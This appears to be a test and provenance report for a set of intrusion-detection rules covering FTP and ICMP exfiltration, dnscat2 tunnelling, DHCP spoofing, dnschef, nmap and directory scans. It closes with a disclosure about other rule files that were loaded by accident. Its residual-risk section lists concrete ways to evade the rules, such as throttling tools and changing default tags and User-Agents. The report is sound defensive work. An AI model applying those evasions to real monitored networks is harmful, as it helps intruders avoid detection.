Files: `mmt-rules/340-343, 345-356.*.xml`; `lab/mmt/G2/labs/<lab>/` (mission.md, expect.json, mechanism.md, compose file, generator and victim files, `out/*.provenance.json`, `out/verify.json`, `out/*.md`); `lab/mmt/G2/pcap/` (25 pcaps under 1 MB, `SHA256SUMS`, `NOT-COMMITTED.txt`); `lab/mmt/G2/run_tests.sh`, `test-results.txt`, `check_attack_signal.txt`, `questions.md`, `dpi-requests/`.

### Matrix: alerts per rule on every trace, all 16 rules loaded together

```
pcap                                      340  341  342  343  345  346  347  348  349  350  351  352  353  354  355  356
340-ftp-exfil.attack                        2    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
340-ftp-exfil.benign                        0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
341-icmp-exfil.attack                       0    1    0    0    0    0    0    0    0    0    0    0    0    0    0    0
341-icmp-exfil.attack-xfill                 0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
341-icmp-exfil.benign                       0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
342-dnscat2.benign                          0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
342-dnscat2.domain                          0    0    0    1    0    0    0    0    0    0    0    0    0    0    0    0
342-dnscat2.tag                             0    0    2    0    0    0    0    0    0    0    0    0    0    0    0    0
345-knockd.attack                           0    0    0    0    1    0    0    0    0    0    0    0    0    0    0    0
345-knockd.benign                           0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
346-teamviewer.benign                       0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
346-teamviewer.tv-tcp                       0    0    0    0    0    3    0    1    0    0    0    0    0    0    0    0
346-teamviewer.tv-udp                       0    0    0    0    0    0    2    1    0    0    0    0    0    0    0    0
349-dhcp-spoof.benign                       0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
349-dhcp-spoof.rogue                        0    0    0    0    0    0    0    0    2    1    0    0    0    0    0    0
349-dhcp-spoof.starvation                   0    0    0    0    0    0    0    0    3    0    0    0    0    0    0    0
351-dnschef.attack                          0    0    0    0    0    0    0    0    0    0    3    0    0    0    0    0
351-dnschef.benign                          0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
351-dnschef.lookalike                       0    0    0    0    0    0    0    0    0    0    3    0    0    0    0    0
352-ssh-2200.attack                         0    0    0    0    0    0    0    0    0    0    0    4    0    0    0    0
352-ssh-2200.benign                         0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
353-nmap-vuln.attack                        0    0    0    0    0    0    0    0    0    0    0    0 1135    1    7    0
353-nmap-vuln.benign                        0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
355-web-dirscan.benign                      0    0    0    0    0    0    0    0    0    0    0    0    0    0    0    0
355-web-dirscan.dirb                        0    0    0    0    0    0    0    0    0    0    0    0    0    0    1    0
355-web-dirscan.gobuster                    0    0    0    0    0    0    0    0    0    0    0    0    0    0    1    1
```

Alert multiplicity: 340, 352 one per matching message; 341, 343, 349, 354, 355 one per window; 342, 346, 347, 348, 350, 351, 353, 356 throttled per pair (or client) and period (see each rule's Thresholds line). Score per flow or per pcap, never on raw alert counts.

### DPI checks

`dpi-lookup check` printed OK for every attribute the rules read. `probe_attrs.sh` on the attack traces: ftp.packet_request 14 and ftp.packet_request_parameter 8 packets (340 reads tcp.p_payload instead, so FTP on any port is covered); udp.p_payload/udp.len on 40 of 40 dnscat2 packets, while `dns.queries` was extracted on 0 packets (DNS rules parse the name from the payload); icmp.p_data points at the ICMP header (found by a debug rule: icmp.p_hdr did not); ssh.packet_count 45, teamviewer.packet_count 47 (TCP) and 12 (UDP), dhcp.packet_count 200: those protocols are classified but expose no fields (WORKAROUND, `lab/mmt/G2/dpi-requests/`); http.user_agent and http.response on 961 gobuster packets; `dpi-lookup proto openvpn`: missing.

### Capture profiles

`test_rule.sh --profiles rule-test --cyberlab $CL` for every rule: pcapng copies give the same verdict as the originals for all 16 rules; checksum-bad copies too, except the ICMP-only traces (341), where cyberlab reports checksum-bad not applicable (no TCP/UDP segment) — NOTE, not a failure.

## Trace provenance

| Trace | Origin | Frames | sha256 (16) | Lab |
|---|---|---|---|---|
| mmt-g2-340-ftp-exfil/attack.pcap | lab capture | 70 | 6b1b1b8022ac4e93 | lab/mmt/G2/labs/mmt-g2-340-ftp-exfil |
| mmt-g2-340-ftp-exfil/benign.pcap | lab capture | 134 | e7a57aa7ed624c7a | lab/mmt/G2/labs/mmt-g2-340-ftp-exfil |
| mmt-g2-341-icmp-exfil/attack.pcap | lab capture | 60 | 07701e53fe4ee2d6 | lab/mmt/G2/labs/mmt-g2-341-icmp-exfil |
| mmt-g2-341-icmp-exfil/attack-xfill.pcap | lab capture | 20 | 96ba5388075c50c3 | lab/mmt/G2/labs/mmt-g2-341-icmp-exfil |
| mmt-g2-341-icmp-exfil/benign.pcap | lab capture | 28 | ab141e401ccb5b1b | lab/mmt/G2/labs/mmt-g2-341-icmp-exfil |
| mmt-g2-342-dnscat2/benign.pcap | lab capture | 26 | 9bceae0114eaa07e | lab/mmt/G2/labs/mmt-g2-342-dnscat2 |
| mmt-g2-342-dnscat2/domain.pcap | lab capture | 40 | a6559bd1527e905f | lab/mmt/G2/labs/mmt-g2-342-dnscat2 |
| mmt-g2-342-dnscat2/tag.pcap | lab capture | 40 | c7466ebd3993017d | lab/mmt/G2/labs/mmt-g2-342-dnscat2 |
| mmt-g2-345-knockd/attack.pcap | lab capture | 54 | bfe9ea7c4179f1e0 | lab/mmt/G2/labs/mmt-g2-345-knockd |
| mmt-g2-345-knockd/benign.pcap | lab capture | 76 | e0cadfcc446b280f | lab/mmt/G2/labs/mmt-g2-345-knockd |
| mmt-g2-346-teamviewer/benign.pcap | crafted (synthetic) | 330 | a514a88d59b0d8eb | lab/mmt/G2/labs/mmt-g2-346-teamviewer |
| mmt-g2-346-teamviewer/tv-tcp.pcap | crafted (synthetic) | 66 | e58e1c70b21e4c27 | lab/mmt/G2/labs/mmt-g2-346-teamviewer |
| mmt-g2-346-teamviewer/tv-udp.pcap | crafted (synthetic) | 28 | da804c95870fe3ef | lab/mmt/G2/labs/mmt-g2-346-teamviewer |
| mmt-g2-349-dhcp-spoof/benign.pcap | lab capture | 12 | c3ae6f47cf562893 | lab/mmt/G2/labs/mmt-g2-349-dhcp-spoof |
| mmt-g2-349-dhcp-spoof/rogue.pcap | lab capture | 199 | b8f1c5ef8bed804e | lab/mmt/G2/labs/mmt-g2-349-dhcp-spoof |
| mmt-g2-349-dhcp-spoof/starvation.pcap | lab capture | 200 | 643ffe58e6ac0f89 | lab/mmt/G2/labs/mmt-g2-349-dhcp-spoof |
| mmt-g2-351-dnschef/attack.pcap | lab capture | 24 | e11d2207a4bc9f6e | lab/mmt/G2/labs/mmt-g2-351-dnschef |
| mmt-g2-351-dnschef/benign.pcap | lab capture | 24 | a17f9cf24757fe70 | lab/mmt/G2/labs/mmt-g2-351-dnschef |
| mmt-g2-351-dnschef/lookalike.pcap | lab capture | 24 | 5c58cdaeeddfc7ba | lab/mmt/G2/labs/mmt-g2-351-dnschef |
| mmt-g2-352-ssh-2200/attack.pcap | lab capture | 83 | a81597c83e550350 | lab/mmt/G2/labs/mmt-g2-352-ssh-2200 |
| mmt-g2-352-ssh-2200/benign.pcap | lab capture | 83 | 26ee1f55b0fe661d | lab/mmt/G2/labs/mmt-g2-352-ssh-2200 |
| mmt-g2-353-nmap-vuln/attack.pcap | lab capture | 15395 | dc9d2d25301f3bcd | lab/mmt/G2/labs/mmt-g2-353-nmap-vuln |
| mmt-g2-353-nmap-vuln/benign.pcap | lab capture | 88 | e9d2bfa19fa61952 | lab/mmt/G2/labs/mmt-g2-353-nmap-vuln |
| mmt-g2-355-web-dirscan/benign.pcap | lab capture | 192 | a437eff87383aab8 | lab/mmt/G2/labs/mmt-g2-355-web-dirscan |
| mmt-g2-355-web-dirscan/dirb.pcap | lab capture | 1930 | ff459b483b040961 | lab/mmt/G2/labs/mmt-g2-355-web-dirscan |
| mmt-g2-355-web-dirscan/gobuster.pcap | lab capture | 2018 | 294b8148eecdebc8 | lab/mmt/G2/labs/mmt-g2-355-web-dirscan |

Images: debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e (ProFTPD, curl, OpenSSH, nmap 7.93, dirb 2.22, gobuster 3.5, hping3, knockd, dnsmasq, dig), nginx:1.27-alpine@sha256:65645c7bb6a0661892a8b03b89d0743208a18dd2f3f17a54ef4b76fb8e2f2a10, python:3.12-slim@sha256:aa943ce411423c7582288f18707ff66eddcbaeb510502d747a72aeb34f30d159 (dnschef a395411 + dnslib 0.9.25; DHCPig ca83d8b + scapy 2.5.0), ruby:3.3@sha256:21e6a512… (dnscat2 server 42f8d78), cyberlab/tools:local. Each lab's `out/<trace>.provenance.json` has every image id and file hash; `out/<trace>.md` documents the trace. Pcaps under 1 MB are in `lab/mmt/G2/pcap/` with `SHA256SUMS`; the nmap attack trace (2.2 MB) stays on the DGX (hash in `pcap/NOT-COMMITTED.txt`).

## Existing rules

None comparable — searched the Montimage mmt-security `rules/` (143 files) for teamviewer, dhcp, dnscat, nmap, knock, gobuster, dirb, dnschef, STOR, icmp, ssh: only 1.ssh (SSH brute force on 22), 20.icmp_flood and 51.ping_of_death match a word, none detects these attacks; and `examples/*/` rules: the pilot's 265.tcp_port_scan is the same design as 354 (reused on purpose, new id).

## Deviations from the skill (environment)

- No repo sync, no git, no `add_check.sh`/`regression.sh`/`check/` registration: the task forbids git changes and the MMT shim has no mmt-security checkout. The bundle is the record.
- No `--valgrind`: unsupported through the shim (setup notes, gotcha 2).
- Default benign set not run: `benign scenarios unavailable: 3-container cap on the shared DGX` (benign-noise starts about 12 services). Each rule was instead checked on its own same-protocol benign trace and on every other trace of this group (matrix).
- DPI requests written to `lab/mmt/G2/dpi-requests/` (not `docs/dpi-requests/`), not filed.
- Work dir `~/experiments/attack-us26-b2/rulegen/mmt-G2/WORK` (not `~/.cache`); unattended questions with the answers used: `lab/mmt/G2/questions.md`.
- Step-5 candidate designs for the threshold rules were not run as separate variants; thresholds follow the pilot's precedents and the lab rates (residual risk below).

## Residual risks and evasions

- **Threshold rules on lab rates only** (341, 343, 345, 349, 354, 355): the lab ran on a LAN at full speed; a throttled tool (hping3 -i u2000000, dnscat2 with a long delay, gobuster delay, nmap -T1) stays below the thresholds. Windows are tumbling, so a burst split across two windows can need up to twice the count.
- **Tool fingerprints** (340, 342, 346-348, 351, 353, 356) are evaded by changing the tool's default (rename the Caldera upload, change the dnscat2 tag, set a TTL in dnschef, change the nmap or gobuster User-Agent). They generalise to the named tool at its defaults only.
- **Crafted evidence** (346-348): TeamViewer's real framing, timing and port choice in the dataset may differ; only the bytes documented by nDPI, ET Open and the TeamViewer KB are tested. Real sessions on 443 send TLS-like data after the first messages, so 346 relies on 5938, the first 4 messages, or the DynGate fallback.
- **dnscat2 server did not answer** (Ruby 3.3): the traces hold the client's session-opening queries repeated each second, not an established session. The rules read only query names, whose format (hex, tag, domain) is the same for every dnscat2 packet type; rule 343's minimum (18 hex digits) was set from the protocol document's idle-poll size, which the lab did not capture (UNTESTED on real idle polls).
- **Look-alikes with FPR impact on the benchmark's benign traffic**: 351 fires on dnsmasq host records with TTL 0 queried without EDNS; 352 on any SSH on a port other than 22; 348 on browsing teamviewer.com sub-domains other than www; 343 on hash-lookup services using hex labels at more than 10 per minute; 349 on 20 machines starting DHCP within 10 s; 350 on two cooperating DHCP servers; 355 on pages with 30+ missing resources.
- **Global state**: 349 keeps one window for the whole capture (one segment assumed); 350 tracks at most 8 servers; hashed per-pair tables (4096 slots) can collide under heavy traffic, losing or repeating an alert.
- **DPI workarounds**: payload parsing assumes one message per segment at offset 0 (STOR line, SSH banner, HTTP status line); pipelined or split segments can hide a match.

## Fairness disclosure (added by the orchestrator from this writer's final summary)

An early rsync copied other writers' rule files (MMT 320–332 and 360–371) into this writer's DGX work directory, and one
test run loaded them. The writer saw their file names and that two of them fired on its nmap and dirb traces. It did not
read their contents and deleted the copies before the final runs. No rule of this group was changed because of them.
